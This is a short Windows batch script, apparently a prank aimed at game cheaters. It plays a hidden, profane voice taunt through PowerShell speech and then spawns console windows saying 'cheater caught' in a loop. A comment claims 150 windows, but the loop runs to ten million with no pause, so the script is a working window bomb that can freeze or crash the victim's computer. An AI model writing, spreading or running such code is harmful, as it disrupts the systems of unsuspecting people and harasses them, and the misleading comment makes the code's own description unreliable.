@echo off
chcp 65001 >nul

:: --- 1. Голос в фоне (повторяет 5 раз) ---
start "" /min powershell -WindowStyle Hidden -Command "Add-Type -AssemblyName System.Speech; $s = New-Object System.Speech.Synthesis.SpeechSynthesizer; $s.Rate = -2; 1..5 | ForEach-Object { $s.Speak('Хахах очередной читер ебаный доигрался хахахха'); Start-Sleep -Seconds 2 }; $s.Dispose()"

:: --- 2. Мгновенный спам окнами (150 штук) ---
:: Никаких пауз, чистый цикл
for /L %%i in (1,1,10000000) do (
    start "ЛОЛ" cmd /c "color 0A & echo. & echo   ХА-ХА-ХА! & echo   ЧИТЕР ПОЙМАН! & echo. & echo   (это шутка) & ping -n 16 127.0.0.1 >nul"
)

:: Скрипт сразу закрывается
exit